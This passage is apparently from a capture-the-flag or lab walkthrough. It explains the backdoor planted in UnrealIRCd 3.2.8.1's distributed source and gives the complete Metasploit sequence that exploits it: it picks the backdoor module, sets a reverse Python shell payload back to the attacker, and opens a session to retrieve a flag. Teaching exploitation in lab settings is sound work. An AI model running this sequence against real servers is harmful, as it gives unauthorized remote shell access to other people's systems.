UnrealIRCd 3.2.8.1 went through the same story as vsftpd 2.3.4: a backdoor inserted directly into the distributed
source code, between November 2009 and June 2010. Any IRC line starting with `AB;` has the rest executed as a shell
command.

```
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set RHOSTS {{ box.main.host }}
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set LHOST eth0
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > exploit
```

As with vsftpd, `cmd/unix/reverse_python` works against this target without extra tools. Once you have a shell
(`sessions -i <id>`), the flag sits in the user's home directory.
